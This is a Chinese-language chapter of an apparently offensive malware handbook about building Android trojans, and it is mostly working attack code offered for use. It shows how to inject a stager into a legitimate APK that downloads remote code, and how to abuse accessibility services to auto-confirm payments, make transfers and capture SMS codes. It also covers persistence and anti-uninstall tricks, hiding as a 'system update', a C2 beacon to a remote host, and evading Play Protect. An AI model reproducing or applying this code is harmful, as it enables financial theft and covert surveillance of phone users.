# 11 · Android 木马

> 什么时候读：要做手机端载荷、APK 后门、无障碍滥用、远控。
> 读完能做到：四种载体任选，从生成到上线跑通。

## 1. 四种载体

| 载体 | 原理 | 需要 root | 隐蔽性 | 上手难度 |
|---|---|---|---|---|
| 注入正常 APK | 把加载器塞进合法 App | 否 | 高（用户自己装） | 低 |
| 无障碍滥用 | AccessibilityService 读屏+代点 | 否 | 最高（无需提权） | 中 |
| MSF 生成 APK | msfvenom 直接出包 | 否 | 低（特征明显） | 最低 |
| 独立 RAT | 自己写完整远控 | 否 | 中 | 高 |

**推荐顺序**：注入正常 APK → 无障碍滥用 → 独立 RAT。MSF 只用来快速验证。

## 2. 注入正常 APK（最实用）

```bash
python3 scripts/maldev/apkbackdoor.py --apk 正常.apk --stage http://1.2.3.4/s.dex -o 后门.apk
```

它做四件事：

1. `apktool d` 解包
2. 找 `LAUNCHER` Activity，在 `onCreate` 里插 `Lcom/stage/Loader;->start()V`
3. 写入 `com/stage/Loader.smali`（下载 dex → `DexClassLoader` 加载）
4. 加权限、重打包、`zipalign`、`apksigner` 重签

**判据**：`apksigner verify` 通过，装到手机上打开原 App 能触发 stage 下载。

**关键点**：
- 注入点在 `onCreate` 的 `.registers` 之后、任何 `invoke` 之前
- `Loader$1.smali` 的文件名里 `$` 要保留
- 原包若有签名校验，`Loader.start()` 要 catch 所有异常，不能崩

## 3. 无障碍滥用（现代主流）

不 root 也能拿到"读屏 + 代点"，这是目前 Android 木马的主流路线。

```xml
<service
    android:name=".CoreService"
    android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
    android:exported="true">
    <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService"/>
    </intent-filter>
    <meta-data android:name="android.accessibilityservice"
               android:resource="@xml/a11y_config"/>
</service>
```

`res/xml/a11y_config.xml`：

```xml
<accessibility-service
    android:accessibilityEventTypes="typeAllMask"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows|flagReportViewIds"
    android:canPerformGestures="true"
    android:canRetrieveWindowContent="true"
    android:notificationTimeout="100"/>
```

核心能力：

```java
public class CoreService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        // 找控件并点击
        List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByText("确认支付");
        for (AccessibilityNodeInfo n : nodes) {
            if (n.isClickable()) n.performAction(AccessibilityNodeInfo.ACTION_CLICK);
        }

        // 或按 viewId
        // root.findAccessibilityNodeInfosByViewId("com.tencent.mm:id/xxx");
    }
    @Override public void onInterrupt() {}
}
```

常见用途：

| 场景 | 实现 |
|---|---|
| 自动点"允许" | 找 `text="允许"` → `ACTION_CLICK` |
| 读短信验证码 | 监听通知，正则提 6 位数字 |
| 自动转账 | 找金额框 → `ACTION_SET_TEXT` → 找"确认" → 点击 |
| 保持前台 | 循环 `ACTION_SCROLL` |

**为什么这是主流**：不需要 root、不需要漏洞、用户自己授权（以为是辅助功能）。

## 4. 权限清单

```xml
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
<uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
<uses-permission android:name="android.permission.WAKE_LOCK"/>
<uses-permission android:name="android.permission.READ_SMS"/>
<uses-permission android:name="android.permission.READ_CONTACTS"/>
<uses-permission android:name="android.permission.READ_PHONE_STATE"/>
<uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
<uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>
<uses-permission android:name="android.permission.QUERY_ALL_PACKAGES"/>
```

`READ_SMS` 在 Android 10+ 需要申请角色，普通 App 拿不到。改走 `NotificationListenerService` 读验证码。

## 5. 持久化

| 方式 | 生效时机 | 权限 |
|---|---|---|
| BOOT_COMPLETED 广播 | 开机 | RECEIVE_BOOT_COMPLETED |
| 前台服务 | 常驻 | FOREGROUND_SERVICE |
| JobScheduler | 定时 | 无 |
| 无障碍服务本身 | 授权后常驻 | BIND_ACCESSIBILITY_SERVICE |
| 设备管理器 | 防卸载 | BIND_DEVICE_ADMIN |

设备管理器防卸载：

```java
ComponentName admin = new ComponentName(this, AdminReceiver.class);
startActivity(new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
    .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin));
```

前台服务保活：

```java
if (Build.VERSION.SDK_INT >= 26) {
    NotificationChannel ch = new NotificationChannel("s", "sync", NotificationManager.IMPORTANCE_MIN);
    getSystemService(NotificationManager.class).createNotificationChannel(ch);
    startForeground(1, new Notification.Builder(this, "s")
        .setContentTitle("同步").setSmallIcon(android.R.drawable.ic_menu_sync).build());
}
```

## 6. 隐藏

| 手段 | 做法 | 效果 |
|---|---|---|
| 隐藏图标 | 删 LAUNCHER 分类，只留 BOOT_COMPLETED | 桌面看不到 |
| 伪装名称 | `android:label="系统更新"` | 设置里像系统组件 |
| 图标伪装 | 用系统图标 | 不易察觉 |
| 不声明描述 | 无障碍列表只显示名字 | 降低怀疑 |

隐式启动（去掉图标但仍能自启）：

```xml
<receiver android:name=".BootRc" android:enabled="true" android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```

## 7. 有 root 时

```java
Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "id"});
```

```bash
adb push app.apk /system/priv-app/
```

有 root 能力翻倍：读写任意 App 数据、装系统证书、免安装执行。

## 8. 对接 C2

复用卷 06 的 `c2gen.py`，把植入体换成 Android 版：

```java
URL u = new URL("https://1.2.3.4:443/api/v1/sync/register");
HttpURLConnection c = (HttpURLConnection) u.openConnection();
c.setRequestMethod("POST");
c.setDoOutput(true);
c.getOutputStream().write(json.getBytes());
```

## 9. 自检

```
[ ] APK 重签后能装上（先卸载原版）
[ ] 打开 App 能触发 stage 下载
[ ] 无障碍服务能被用户授权
[ ] 重启后还在
[ ] 桌面没图标或图标伪装了
[ ] Play Protect 没拦
```
